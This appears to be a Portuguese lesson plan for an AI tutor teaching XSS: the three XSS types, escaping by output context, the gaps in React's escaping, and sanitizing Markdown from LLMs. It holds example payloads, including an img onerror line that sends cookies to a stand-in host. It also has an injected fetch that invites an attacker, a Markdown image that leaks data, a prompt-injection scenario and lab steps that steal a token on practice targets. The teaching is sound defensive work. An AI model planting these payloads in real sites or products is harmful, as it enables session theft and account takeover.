---
name: aula-2-4
description: Aula 2.4, XSS. O aluno explora XSS refletido, armazenado e de DOM, sabe onde o React escapa e onde não (dangerouslySetInnerHTML, URLs, Markdown de usuário ou de LLM) e corrige com escape por contexto e sanitização. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 2.4: XSS

**Goal:** o aluno sabe o que um script do atacante faz dentro da origem dele (com ou sem token legível), executa uma vez cada um dos três tipos de XSS, escolhe o escape pelo contexto de saída, lista as saídas em que o React não protege, trata texto de usuário e de modelo como HTML hostil e corrige com Markdown sem HTML cru e DOMPurify, antes de pôr a CSP por cima na 2.5.

Contexto para discorrer, do seu jeito: abra por uma cena banal. A dona da loja entra no painel de manhã e lê as avaliações dos clientes. Uma delas diz "Ótimo bolo!" e traz uma imagem quebrada ao lado. Ela nem repara. Naquele segundo, o navegador dela executou um código que o "cliente" escreveu no campo de avaliação, com a sessão dela aberta. Ninguém invadiu servidor, ninguém adivinhou senha: alguém só digitou num formulário.

Isso importa para quem constrói com IA por dois motivos. O agente repete que "o React já protege", e quase sempre é verdade, até a tela em que não é. E todo chatbot que ele coloca num produto escreve na página um texto que outra pessoa influenciou. O caminho da aula: o que o script ganha, por onde ele entra, como cada lugar da página se defende, onde o React não alcança e, por fim, o texto do modelo. Fica para depois: a CSP como segunda camada (2.5), SVG enviado como logo (6.4) e injeção de prompt com vazamento por imagem (9.1 a 9.3).

## Antes de começar

- **HTML é texto que o navegador interpreta** (2.1): ele lê caractere por caractere, e um `<` pode abrir uma tag. Algumas tags executam código sozinhas, como `<script>` ou um `<img>` com `onerror`.
- **Origem e same-origin policy** (2.3): script de outra origem não lê a sua página. Script da *sua* origem lê e faz tudo.
- **As defesas de origem** (2.3): `SameSite`, conferência de `Origin` e token anti-CSRF perguntam de onde veio a requisição.
- **Caminhos A e B** (2.2): no A, o JavaScript da página lê o token de sessão; no B, a sessão está num cookie `HttpOnly`, que ele não lê.

## Como explicar

### o-que-xss-da

**Comece por:** "toda defesa da última aula pergunta: de onde veio este pedido? O que acontece se a resposta for *daqui mesmo*?"

**A ideia:** a sua página é montada juntando o HTML que você escreveu com textos que outras pessoas digitaram. O navegador recebe tudo num texto só e não tem como saber quem escreveu cada pedaço. Se o pedaço do cliente contém algo que executa, ele executa, como se fosse código seu. Isso é **XSS** (*cross-site scripting*): script do atacante rodando na **sua** origem, no navegador da vítima.

**Mostre:** a avaliação da cena, por dentro.

```
O modelo da página:    <p>{avaliação}</p>
O cliente digitou:     Ótimo bolo! <img src=x onerror="fetch('https://fora.example/?c='+document.cookie)">
O navegador recebe:    <p>Ótimo bolo! <img src=x onerror="fetch(...)"></p>
                       a imagem "x" não existe → dá erro → o onerror executa
```

Agora passe pelas defesas da 2.2 e da 2.3, uma por vez, e deixe ele responder a última coluna:

| A defesa | O que ela pergunta | O que o script responde |
|---|---|---|
| `Origin` conferido | de que página partiu? | da sua |
| `SameSite=Strict` | de que site partiu? | do seu |
| token anti-CSRF | você consegue ler a minha página? | consigo, estou nela |
| cookie `HttpOnly` | você consegue ler o cookie? | não, mas o navegador o envia por mim |

A última linha decide o tamanho do estrago. No caminho A, o script lê o cookie `sb-…-auth-token`, com o refresh token dentro, e o atacante continua logado da máquina dele. No caminho B, não há o que copiar, mas isto funciona:

```js
// injetado no painel, com sessão HttpOnly: não lê a sessão, usa
await fetch('/api/atendentes/convites', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'atacante@exemplo.com' }),
})
```

O cookie vai junto e o `Origin` está certo. O servidor vê a dona convidando um atendente. O script também pode trocar o e-mail da conta ou desenhar um "sua sessão expirou, digite a senha" no seu domínio, com o cadeado e tudo.

**Onde confunde:** "meu cookie é `HttpOnly`, então XSS não me afeta". `HttpOnly` tira do atacante a *cópia* da sessão; não tira o *uso* dela enquanto a aba está aberta.

**Se ele travar:** as defesas da 2.3 são o porteiro do prédio, que confere quem vem de fora. O XSS é alguém que já está dentro do seu apartamento e usa o seu interfone: o porteiro ouve a chamada vindo do lugar certo. A imagem quebra num ponto: ninguém entrou à força, foi a sua página que leu o bilhete em voz alta.

**Para ir mais fundo:** a RFC 10017 (seção 5.1.4) dá nome ao caso B: *proxying requests via the user's browser*, usar o navegador da vítima como procurador. E registra o consenso: nenhuma medida dentro do app segura isso depois que o script roda. O que resta é não deixar rodar.

### tres-tipos

**Comece por:** "o efeito é sempre o mesmo. O que muda é: por que caminho o texto do atacante chegou à página?"

**A ideia:** são três caminhos, e cada um muda quem é atingido.

- **Refletido:** o texto vai na requisição e volta na mesma resposta, como um eco. A busca que mostra "Resultados para ..." é o lugar típico. A vítima precisa abrir um link preparado.
- **Armazenado:** o texto é gravado uma vez e servido a todo mundo que abrir a tela. Não precisa de link. É o pior, e o pior lugar dele é o painel admin: o nome que um cliente digitou aparece na sessão mais poderosa do sistema.
- **De DOM:** o servidor não participa. O JavaScript da própria página pega um texto, por exemplo da URL, e o transforma em HTML. O nome vem do **DOM**, que é a página já montada na memória do navegador e que o JavaScript pode mudar.

Dois termos que servem para os três: **fonte** é de onde o texto do atacante vem; **sink** é a linha em que o texto vira HTML ou código. Achar XSS é ligar uma ponta à outra.

**Mostre:**

```
REFLETIDO    GET /busca?q=<script>alert(1)</script>
             200 OK   <p>Resultados para <script>alert(1)</script></p>
             fonte: o parâmetro q     sink: o HTML montado no servidor

ARMAZENADO   POST /avaliacoes  → banco → GET /produto/3, de qualquer visitante
             fonte: o banco           sink: o HTML da página do produto

DE DOM       https://loja.exemplo/ajuda#<img src=x onerror=alert(1)>
             aviso.innerHTML = decodeURIComponent(location.hash.slice(1))
             fonte: location.hash     sink: innerHTML
```

No terceiro, o que vem depois do `#` nunca é enviado ao servidor. O log não mostra nada.

Depois, a surpresa: por que o **payload**, que é o texto que o atacante manda para virar código, é um `<img>`, e não um `<script>`? Porque um `<script>` inserido por `innerHTML` **não executa**; é regra do HTML. Já o `onerror` de uma imagem quebrada executa.

**Onde confunde:** "eu filtro a palavra `script`". O `<img onerror>` não contém essa palavra e executa. Filtro que procura texto perigoso perde sempre; o que resolve é o próximo marco.

**Se ele travar:** refletido é um eco, só ouve quem você fez gritar. Armazenado é um recado no mural da empresa, lê quem passar. De DOM é a sua própria página lendo em voz alta um bilhete que estava grudado no endereço.

**Para ir mais fundo:**
- Outras fontes: `location.search`, `postMessage`, `localStorage`. Outros sinks: `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout` com texto, `href` dinâmico.
- A regra do `innerHTML` engana quem usa SSR. Com `dangerouslySetInnerHTML` renderizado no servidor, o texto chega dentro do HTML da página, e ali até o `<script>` executa.
- Trocar `onerror` por `<svg onload=…>` mostra por que lista de proibidos não fecha: os eventos que executam são dezenas.

### contexto

**Comece por:** uma frase de preparo: "no corpo da página, uma defesa comum é trocar `<` por `&lt;`: aparece igual na tela e não abre tag. Isso se chama **escapar**." Só com isso, faça a pergunta de previsão do marco. O nome da loja aparece em três lugares: um escape só resolve?

**A ideia:** no corpo da página, o `<` é especial porque abre tag. O detalhe que derruba gente experiente: cada lugar da página tem os próprios caracteres especiais, e escapar é trocar os *daquele* lugar. O lugar onde o dado cai se chama **contexto de saída**, e é ele que escolhe o tratamento.

**Mostre:**

| Onde o dado cai | O que o atacante tenta | O tratamento |
|---|---|---|
| corpo: `<p>AQUI</p>` | abrir uma tag com `<` | escapar `<`, `>` e `&` |
| atributo: `value="AQUI"` | fechar a aspa e criar outro atributo | aspas sempre, e a aspa do dado escapada |
| endereço: `href="AQUI"` | `javascript:alert(1)` | lista de esquemas permitidos: `http:` e `https:` |
| dentro de `<script>` | `</script>` para fechar o bloco | JSON com `<` escapado |
| CSS | várias coisas | não ponha dado de usuário ali |

Pare na linha do endereço. `javascript:alert(1)` não tem `<`, nem aspa, nem `&`. O escape de HTML olha, não acha nada para trocar e devolve igual. O perigo está no significado, não nos caracteres. O código dos dois casos que o framework não faz por ele:

```ts
// endereço: só http e https passam
function linkSeguro(valor: string): string | null {
  try {
    const url = new URL(valor)
    return ['http:', 'https:'].includes(url.protocol) ? url.href : null
  } catch {
    return null
  }
}

// JSON dentro de <script>: sem a troca, um "</script>" no nome da loja fecha o bloco
const json = JSON.stringify(dados).replace(/</g, '\\u003c')
```

O `linkSeguro` é para endereço externo completo: `/produto/3`, `mailto:` e `loja.com.br` sem `https://` também voltam `null`. E `null` quer dizer "não mostre o link".

Por que `new URL` e não `startsWith('javascript:')`? Porque o navegador aceita ` JaVaScRiPt:` e até `java` e `script` separados por uma quebra de linha. O `new URL` lê como o navegador lê; a comparação de texto, não.

Falta a ordem, que são duas regras. **Escape por último, na saída:** quem escapa ao salvar no banco não sabe ainda onde o dado vai cair, e ainda manda um `P&amp;B` para o SMS do cliente. **Decodifique uma vez só, no começo:**

```
chega        %253Cimg...
decodifica   %3Cimg...     ← o filtro olha aqui e não vê "<"
decodifica   <img...       ← a segunda vez criou a tag depois da conferência
```

**Onde confunde:** tratar "escapado" como uma qualidade do dado, que ele carrega para todo lado. Não é. Escapado *para quê?* O mesmo nome, escapado para o corpo do HTML, continua perigoso num `href`.

**Se ele travar:** pense em aspas numa frase entre aspas. Dentro do texto, a aspa confunde onde a fala termina; numa lista de compras, aspa não confunde nada, e quem confunde é a vírgula. Cada formato tem o seu caractere que "muda de assunto".

**Para ir mais fundo:** sem aspas no atributo, um espaço basta: `<input value=AQUI>` com `x autofocus onfocus=alert(1)` vira três atributos. Dado que entra como parâmetro de uma URL passa por `encodeURIComponent`. No ASVS 5.0: decodificar uma vez (1.1.1) e escapar por último (1.1.2), nível 2; escape por contexto (1.2.1), URL com esquema permitido (1.2.2) e JavaScript/JSON (1.2.3), nível 1.

### react-nao-cobre

**Comece por:** ponha o payload da avaliação num componente: `<p>{avaliacao}</p>`. Na tela aparece o texto `<img src=x onerror=...>`, e nada executa. "Então, com React, XSS acabou?"

**A ideia:** tudo que passa por `{ }` no JSX é escapado, no corpo e em atributo. É uma proteção real, e é por ela que o XSS ficou mais raro. Mas ela mora *num caminho*: o valor que entra como texto pelo JSX. Existem portas que não passam por esse caminho, e o trabalho dele é conhecer a lista.

**Mostre:**

```tsx
<p>{avaliacao}</p>                                        // ok: aparece como texto

<div dangerouslySetInnerHTML={{ __html: avaliacao }} />   // HTML cru
caixa.current.innerHTML = avaliacao                       // HTML cru, por fora do React
<div {...opcoesDoUsuario} />                              // o objeto pode trazer dangerouslySetInnerHTML
window.location.href = loja.site                          // é endereço, e o React nem participa

// route handler que devolve HTML montado em texto
return new Response(`<h1>${loja.nome}</h1>`, {
  headers: { 'Content-Type': 'text/html; charset=utf-8' },
})
```

Falta o `<a href={loja.site}>`. O React escapa o valor como atributo, mas, como vimos, o problema ali é o esquema. O React 19 resolve uma parte: troca `javascript:` em atributo renderizado por um endereço que só lança erro. O 18 apenas avisava no console. O `router.push` do Next.js atual também recusa `javascript:`. `window.location` e `window.open`, que são do navegador, não recusam nada. Em vez de decorar quem cobre o quê, passe todo endereço de usuário pelo `linkSeguro` do marco anterior, e confira o `null` antes de navegar: `window.location.href = null` leva a um endereço chamado "null".

**Onde confunde:** procurar `dangerouslySetInnerHTML` no projeto, não achar e declarar o app limpo. É uma porta de seis: os cinco casos do exemplo depois do "ok" e o `href`, que vem logo abaixo dele. E biblioteca de terceiros que recebe "HTML" ou "conteúdo" como propriedade costuma usar a mesma porta por dentro.

**Se ele travar:** duas perguntas para qualquer linha: quem escreveu este valor? Quem o transforma em HTML, endereço ou código? Se a primeira resposta é "alguém de fora" e a segunda não é "o JSX", pare ali.

**Para ir mais fundo:**
- Para texto que é texto, sem React, use `textContent` em vez de `innerHTML` (ASVS 3.2.2, nível 1).
- JSON no layout, dentro de `<script>`, costuma entrar por `dangerouslySetInnerHTML`: vale a troca do `<`.
- `data:` em `href` o React não troca; os navegadores atuais bloqueiam a navegação da página para ele, mas num `src` de iframe ele carrega.
- **Trusted Types** inverte a regra: o navegador passa a recusar texto cru nos sinks e só aceita valor que passou por uma função sua. Funciona em todos os navegadores grandes desde fevereiro de 2026 e se liga por CSP. Conheça a ideia; não é o primeiro passo.

### markdown-de-llm

**Comece por:** "o chatbot respondeu com uma palavra em negrito. O modelo só devolve texto. Quem transformou os asteriscos em negrito?"

**A ideia:** uma biblioteca converteu Markdown em HTML e colocou o resultado na página. E a especificação do Markdown aceita HTML cru no meio do texto. Então renderizar Markdown é renderizar HTML de quem escreveu aquele Markdown.

Quem escreveu? A resposta parece ser do seu sistema, mas o modelo monta o texto a partir do que leu: a pergunta do cliente, o documento da base, a descrição de um produto. Quem escreve em qualquer um desses lugares pode fazer o modelo devolver exatamente o HTML que quiser. É a *injeção de prompt*, assunto do módulo 9; hoje basta a consequência. **Saída de modelo é entrada de usuário** e recebe o mesmo tratamento.

**Mostre:** a mesma resposta em três renderizadores (resultado conferido com marked 18.4, DOMPurify 3.5 e react-markdown 10.1).

```
Seu bolo chega às 15h. <img src=x onerror="alert(1)">
[rastrear](javascript:alert(1)) ![](https://fora.example/x?d=pedido-123)
```

| | a tag com `onerror` | o link `javascript:` | a imagem de fora |
|---|---|---|---|
| `marked` sozinho | **executa** | **executa ao clicar** | carrega |
| `marked` e depois DOMPurify | vira `<img src="x">`, sem `onerror` | perde o endereço | **carrega** |
| `react-markdown`, no padrão | aparece como texto | perde o endereço | **carrega** |

```tsx
// preferido: sem HTML cru e sem dangerouslySetInnerHTML
<ReactMarkdown>{resposta}</ReactMarkdown>

// se precisar mesmo de HTML: sanitizar a saída, colado ao sink
const limpo = DOMPurify.sanitize(marked.parse(resposta, { async: false }))
<div dangerouslySetInnerHTML={{ __html: limpo }} />
```

Dê nome às duas técnicas. **Escapar** faz o HTML virar texto. **Sanitizar** deixa HTML e tira o que executa. O segundo é trabalho de biblioteca, nunca de uma expressão regular sua.

Agora a última coluna. Nenhum script rodou, e mesmo assim o navegador pediu a imagem a um servidor de fora, com um dado na URL. Isso é vazamento sem XSS. O DOMPurify não falhou: uma imagem não executa nada. Quem corta é a CSP da 2.5, e a 9.2 volta ao assunto.

**Onde confunde:** "meu prompt manda o modelo não gerar HTML". Prompt é pedido, não barreira. A barreira fica no código que renderiza.

**Se ele travar:** tire o modelo da frase. Você deixaria um cliente desconhecido escrever HTML direto na tela dos outros? O chatbot que leu o texto desse cliente é só um intermediário.

**Para ir mais fundo:**
- No `react-markdown`, ligar `rehype-raw` liga o HTML cru e pede `rehype-sanitize` logo depois.
- O DOMPurify precisa de um DOM: no navegador já tem; no servidor, precisa do `jsdom`, e atualizado, porque versão velha dele abre brecha mesmo com o DOMPurify certo.
- No padrão, ele tira script e mantém `<form>` e `style`: ainda dá para desenhar um formulário falso. Se o seu conteúdo não usa, proíba as tags na configuração.
- Nunca mexa no HTML depois de sanitizar, e mantenha a biblioteca atualizada. Existem textos que só viram ataque quando o navegador os reinterpreta, o *mutation XSS*.
- Norma: sanitizar com biblioteca (ASVS 1.3.1, nível 1) e tratar Markdown (1.3.5, nível 2); na lista de LLM do OWASP, *Improper Output Handling* é o LLM05 de 2025 e o LLM10 de 2026.

## Marcos

`node .claude/scripts/trilha.js milestone 2.4 <id>`:

- `o-que-xss-da`: ele sabe o que o script faz em cada caminho da 2.2 e por que as defesas de origem não o veem. *Conceito:* o painel admin já usa cookie `__Host-` `HttpOnly` com `SameSite=Strict` e confere `Origin` em toda mutação; um XSS armazenado no painel ainda consegue o quê? Caça quem acha que `HttpOnly` e defesa de CSRF neutralizam XSS.
- `tres-tipos`: ele distingue refletido, armazenado e DOM, aponta fonte e sink em cada um e sabe que `innerHTML` não executa `<script>` mas executa `onerror`. A evidência de ter executado os três em alvo autorizado vem do laboratório: armazenado nos passos 1 e 2, refletido e DOM no 4. Se ele fizer o laboratório depois, feche o marco em sala, com os três exemplos apontados, e diga qual evidência fica devendo.
- `contexto`: ele escolhe o escape pelo lugar onde o dado cai. *Previsão, antes:* o nome da loja aparece num `<p>`, no `href` do link "visitar site" e num JSON dentro de `<script>`; o mesmo escape de HTML protege os três? (Defina escapar em uma frase antes.) Caça quem acha que um escape vale para todo lugar.
- `react-nao-cobre`: ele lista as saídas que ignoram o escape do React, sabe o que o React 19 faz com `javascript:` e o que não cobre.
- `markdown-de-llm`: ele trata Markdown e resposta de modelo como HTML hostil e sabe o que o DOMPurify deixa passar. *Aplicação:* o chatbot da loja lê as perguntas dos clientes e os documentos da loja e responde em Markdown renderizado com `marked` e `dangerouslySetInnerHTML`; quem consegue escrever nessa página, e o que você muda? Caça quem acha que texto do modelo é texto do sistema.

## Caso real

MySpace, outubro de 2005, o "verme Samy". O MySpace deixava enfeitar o perfil com um pouco de HTML e filtrava o perigoso: cortava `<script>`, os atributos `on...` e a palavra `javascript` onde ela aparecesse. Samy Kamkar descobriu que alguns navegadores da época aceitavam `java` e `script` separados por uma quebra de linha, dentro de um estilo. O filtro não via a palavra; o navegador via.

Quem abria o perfil dele, sem clicar em nada, o adicionava como amigo, ganhava no próprio perfil a frase "but most of all, samy is my hero" e uma cópia do código. Quem visitasse *esse* perfil repetia o ciclo. Em menos de 20 horas, pelo relato do próprio Samy, eram mais de um milhão de pedidos de amizade, e o site saiu do ar para manutenção.

Conte depois do marco `tres-tipos`: é armazenado, na forma mais pura. E ligue à 2.3: o MySpace tinha um token anti-CSRF no formulário de adicionar amigo. O script simplesmente leu a página, pegou o token e o mandou junto.

## Laboratório

**O que dá para fazer hoje.** Os passos 1 e 4, inteiros: o roubo e os outros dois tipos. A parte do Balcão (passos 2 e 3) ainda não foi publicada e fica para depois, sem prejuízo da aula. A correção se vê no próprio passo 1.

**Corrigir o que atacou.** O armazenado ele corrige no código, no passo 1. O do tipo DOM, que o passo 4 ataca, ele corrige no Juice Shop, no desafio de código *DOM XSS*.

- **Abra**, depois de `./oficina subir juice-shop`, `http://127.0.0.1:3080/#/coding-challenge/localXssChallenge` (na VM, `http://<IP-DA-VM>:3000` e o mesmo final). Abre direto, mesmo sem ter feito o ataque. A página é em inglês, e o aviso de cookies cobre o botão Submit: feche-o antes. As correções saem em ordem sorteada; leia o que muda, não o número.
- **Procure** (*Find It*) a linha em que o texto da busca passa por `bypassSecurityTrustHtml`. O Angular escapa sozinho, como o React, e essa função desliga a proteção: é a prima do `dangerouslySetInnerHTML`.
- **Escolha** (*Fix It*) a que tira o desvio e usa o texto puro. As outras três só trocam o desvio por outro, de URL, de script ou de estilo. A proteção continua desligada, agora no contexto errado.
- **Entendeu se** ele aponta a fonte (o `q` do endereço) e o sink (o `innerHTML` da página de resultados), e diz o que faria se a busca precisasse mesmo mostrar HTML: passar pelo DOMPurify, sem desligar o escape.

Na oficina, no navegador do Burp. É ★. Uns 60 minutos, fora da sala. O servidor de escuta é do kit (`./balcao escuta`, que já funciona sem o Balcão): ele só mostra cada requisição que recebe. Os comandos rodam na caixa, em `~/oficina/kit`. Quem usa a VM deixa aberto, no computador, `node oficina-kit/tunel.mjs`.

1. **vulnerable-node, lab 05.** `./oficina subir vulnerable-node` (`http://127.0.0.1:8888` no Docker Desktop) e, em outro terminal da caixa, `./balcao escuta`. Como a vítima (`alice` / `alice123`), gere o token de API na tela da conta, para haver o que roubar. Saia, entre como `bob` / `bob123` e poste no produto 3 a avaliação com o payload do documento do lab (`~/alvos/vulnerable-node/docs/labs/05-xss-token-theft.md`), trocando `http://localhost:8890` por `http://localhost:4000`: o coletor é a escuta, e não é preciso rodar o do documento. Volte como a vítima e abra o produto. *Esperado:* o token aparece na escuta, em `GET /steal?t=...`, e funciona num `curl` à API. Corrija em `views/product_detail.ejs`, como o documento mostra, rode `./oficina refazer vulnerable-node` e abra de novo: o payload vira texto e a escuta fica quieta. *Se a escuta ficar quieta já no ataque:* veja no DevTools se o `<img>` está no HTML e se a requisição saiu.
2. **Balcão.** Ache onde texto de usuário vira HTML e onde a resposta do chatbot vira HTML (o kit usa um LLM falso, sem chave, que repete o trecho do documento). Plante, como lojista de teste, um payload armazenado que lê o token legível da loja e o manda à escuta: é o do primeiro marco, com o endereço da escuta e `encodeURIComponent(document.cookie)`. Abra a página como a vítima. *Esperado:* a escuta recebe uma requisição com o cookie `sb-…` na URL. *Se vier sem cookie:* a vítima não está logada naquele endereço; `localhost` e `127.0.0.1` têm cookies diferentes.
3. **Corrija:** Markdown sem HTML cru, DOMPurify onde HTML for inevitável, link só `http(s):`. Repita o ataque. *Esperado:* o payload aparece como texto ou some, e a escuta não recebe nada.
4. **Os outros dois tipos.** Opcional para o `conferir`, mas é o que completa o `tres-tipos`: dois labs gratuitos da PortSwigger Academy, feitos para serem atacados (links no `referencias.md`). Refletido: "Reflected XSS into HTML context with nothing encoded". DOM: "DOM XSS in `innerHTML` sink using source `location.search`"; tente primeiro `<script>alert(1)</script>`, veja que não roda e troque por um `<img>` com `onerror`. *Esperado:* a página do lab passa a dizer que está resolvido. O payload de um lab fica naquele lab.

Ele traz: o token recebido na escuta antes, o payload renderizado como texto (ou removido) depois, o contexto de saída de cada sink achado e, se fez o passo 4, os dois labs resolvidos. Passa se o roubo acontece antes, é neutralizado depois, e cada sink tem o contexto nomeado. `./balcao conferir 2.4` confirma de fora.

Sem o Balcão à mão, os passos 1 e 4 valem sozinhos.

## Para fixar

No fim, ele deveria conseguir dizer, sem olhar:

- XSS é código do atacante rodando na minha origem; por isso nenhuma defesa de origem o enxerga, e `HttpOnly` só reduz o estrago.
- Escape depende de onde o dado cai: em HTML troco `<`; em endereço, confiro o esquema.
- O React protege o que passa por `{ }`; o resto é comigo.
- Resposta de modelo é texto de gente desconhecida, e Markdown é HTML.
- No meu sistema, os lugares onde texto de fora vira HTML ou endereço são ___.

Onde isso entra: ele procura no projeto `dangerouslySetInnerHTML`, `innerHTML`, `marked`, `rehype-raw`, `window.location` e `href={`, e responde em cada um quem escreve aquele valor.

Próxima: 2.5, CSP, cabeçalhos e o código de terceiros na página. Gancho: a correção de hoje depende de nenhum dev esquecer o DOMPurify num sink novo; amanhã o navegador passa a recusar o script mesmo quando alguém esquecer.
